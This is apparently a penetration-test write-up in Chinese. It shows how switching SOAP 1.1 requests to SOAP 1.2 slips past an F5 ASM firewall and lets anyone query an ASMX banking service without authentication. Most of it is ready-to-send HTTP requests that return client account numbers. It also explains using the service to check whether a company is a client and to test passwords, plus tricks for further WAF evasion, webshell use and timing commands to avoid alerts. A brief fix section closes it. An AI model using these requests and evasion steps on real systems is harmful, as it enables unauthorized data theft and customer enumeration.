# ASMX SOAP 服务匿名可达：SOAP 1.1 被 F5 ASM 拦，SOAP 1.2 穿透

## 一、场景

- 边缘：F5 BIG-IP ASM，对 SOAP **1.1**（`Content-Type: text/xml` + `SOAPAction` 头）做内容签名拦截。
- 源站：ASP.NET ASMX WebService（IIS），方法本身**不校验调用方身份**。
- 结果：SOAP 1.1 = 拦；SOAP 1.2 = 通，并且匿名返回真实业务数据。

拦截页特征（用于认定"是 WAF 拦，不是端点不存在"）：

```
HTTP/1.1 200
Content-Type: text/html
Content-Length: 9819   （长度固定，随策略变化）
<title>Solicitud Rechazada</title>
（无 X-OneAgent / dtCookie / ASP.NET 源站头）
```

## 二、步骤 0：ASMX 帮助页（存活 + 方法清单）

```
GET /PermissionAndSignatures.asmx HTTP/1.1
Host: <ASMX_HOST>:9082
```

回显要点：

```
HTTP/1.1 200     LEN≈6431
The following operations are supported:
  lastSignaturesConsultation
  passwordConsultation
  queryOrganizationsAccounts
  queryPermissionAndSignatures
（页面里可能带 Dynatrace ruxitagent 之类前端探针，说明是 IIS 源站不是 WAF 页）
```

拿到方法名后就能直接构造 SOAP 调用，不需要 WSDL 解析。

## 三、步骤 1：SOAP 1.1 基线（会被 ASM 拦）

```
POST /PermissionAndSignatures.asmx HTTP/1.1
Host: <ASMX_HOST>:9082
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://tempuri.org/queryOrganizationsAccounts"

<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <queryOrganizationsAccounts xmlns="http://tempuri.org/">
      <Request><CUIT><REAL_CUIT></CUIT></Request>
    </queryOrganizationsAccounts>
  </soap:Body>
</soap:Envelope>
```

回显：F5 ASM 拦截页「Solicitud Rechazada」约 9819B → **1.1 信道不可用**。

## 四、步骤 2：SOAP 1.2 穿透（关键一步）

只做两处改动：**删掉 SOAPAction 头**、**Content-Type 改 application/soap+xml**，信封换 2003/05 命名空间。

```
POST /PermissionAndSignatures.asmx HTTP/1.1
Host: <ASMX_HOST>:9082
Content-Type: application/soap+xml

<soap12:Envelope xmlns:soap12="http://www.w3.org/2003/05/soap-envelope">
  <soap12:Body>
    <queryOrganizationsAccounts xmlns="http://tempuri.org/">
      <Request><CUIT><REAL_CUIT></CUIT></Request>
    </queryOrganizationsAccounts>
  </soap12:Body>
</soap12:Envelope>
```

回显（真实业务数据，匿名）：

```
HTTP/1.1 200
<queryOrganizationsAccountsResponse>
  <queryOrganizationsAccountsResult>
    <COD_R>00</COD_R>
    <COD_E>00</COD_E>
    <Accounts>
      <EcomexAccount><Account>1-100-20-2-0-XXXXXX-0-2-3</Account></EcomexAccount>
      <EcomexAccount><Account>1-100-20-80-0-XXXXXX-0-1-4</Account></EcomexAccount>
      <EcomexAccount><Account>1-100-20-80-0-XXXXXX-0-4-95</Account></EcomexAccount>
    </Accounts>
  </queryOrganizationsAccountsResult>
</queryOrganizationsAccountsResponse>
```

账户号格式 `1-100-20-2-0-<客户号>-0-2-3` 本身也是信息（分行/产品/客户号/校验位分段）。

## 五、步骤 3：把匿名调用做成存在性 oracle

同一请求只改 `<CUIT>`：

| 输入 | 回显 | 含义 |
|---|---|---|
| 本行真实企业客户 | `COD_R=00` / `COD_E=00` + Accounts 明细 | 是该产品客户，返回账户 |
| 真实存在但非本产品客户（两家真实企业实测） | `COD_R=01` / `COD_E=01` / `<Accounts />` | 非客户 |
| 格式非法 | 一般为 01/02 参数校验 | 参数形状不对 |

=> **实时查库**，不是静态回显；`01/01` 可直接当作"该 CUIT 是否为 HBE 客户"的枚举 oracle。

`queryPermissionAndSignatures` 同路径匿名可达：`CUIL=0` + 合法 CUIT + Code 空 → `COD_R=01 / COD_E=02 / <Schema />`，即**契约已定标、缺参数**，说明只要参数齐全同样能取业务数据。契约里的 `passwordConsultation` 是 `CUIL+CUIT+口令` 校验 oracle —— 这类方法只做契约定标，**不要提交真实口令**。

## 六、判据与常见失败原因

- 成功判据：响应体出现 `<XxxResponse>` / `<XxxResult>` 业务结构，或返回 ASMX 的 SOAP Fault（这同样证明已到达业务层）。
- 仍返回 9819B「Solicitud Rechazada」：ASM 对该 CT 也做了签名；退而求其次试 multipart/form-data 形状、换 method、路径变体（`;/`、`%20/`、`../`），或改走同网段其它端口/其它 ASMX 端点。
- 返回 IIS 404/500 而不是拦截页：端点或方法名不对（对照帮助页方法名，注意命名空间 `http://tempuri.org/` 必须匹配）。
- 返回 SOAP Fault "Server was unable to process request"：已穿透，缺参数或参数类型不符 —— 按帮助页/契约补 `<Request>` 子元素。
- 从跳板/webshell 发起时：PowerShell 2.0 用 `WebClient`/`HttpWebRequest`，把回显重定向到文件再解析；命令间隔 ≥1.5s，避免触发主机侧告警。

## 七、影响面

内网任何能访问该端口的主机都可无认证调用业务查询接口，泄露企业账户清单，并可作为客户/口令 oracle 支撑后续攻击。<br>修复：ASM 策略应同时覆盖 SOAP 1.2（`application/soap+xml`）并对 ASMX 方法做认证；ASMX 侧加身份校验/仅限服务账号。